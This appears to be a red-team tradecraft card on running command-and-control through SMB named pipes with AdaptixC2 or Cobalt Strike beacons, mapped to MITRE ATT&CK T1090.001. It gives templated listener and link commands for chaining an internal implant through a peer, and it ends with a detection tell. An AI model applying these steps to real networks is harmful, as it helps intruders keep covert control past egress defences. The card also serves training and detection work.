---
id: adaptix-smb-beacon
title: Egress-less internal C2 over an SMB named pipe (AdaptixC2 / Cobalt Strike SMB beacon)
section: Command & Control
phase: Command & Control
attack:
  tactic: TA0011
  techniques: [T1090.001]
platform: [windows]
certs: [osep, crto]
source: MITRE ATT&CK T1090.001; AdaptixC2 BeaconSMB / Cobalt Strike SMB beacon tradecraft
pair: smb-beacon-namedpipe
---

Not every foothold can reach the internet. A server segment, a locked-down VLAN, a
host whose only egress is blocked — a beacon there can't call home directly. The P2P
answer is to make C2 *relay through a peer*: a child implant binds a named pipe and
speaks SMB to a parent implant that already has egress, so the child's tasking rides
`\\{{hostname}}\pipe\...` over 445 and never opens an outbound session of its own.
The operator links the two from the parent and the child inherits the egress path.

```sh
# AdaptixC2: a BeaconSMB listener binds a named pipe; generate an agent against it,
# run it on the egress-less host, then link to it FROM an implant that can already
# reach the team server — the child's C2 now tunnels through the parent over SMB.
listener BeaconSMB  pipe_name={{share}}        # e.g. pipe_name=mojo.5688.8052.183894939787088
link {{rhost}} {{share}}                        # run from the parent beacon
# Cobalt Strike: the same shape — `jump psexec`/`link` a child SMB beacon over the pipe
```

The move leaves no outbound connection on the child to hunt, but it cannot avoid
*creating the pipe*: the tell is a named pipe appearing on an internal host and an SMB
connection peer-to-peer between two workstations that have no business talking 445 to
each other — see the paired detection.
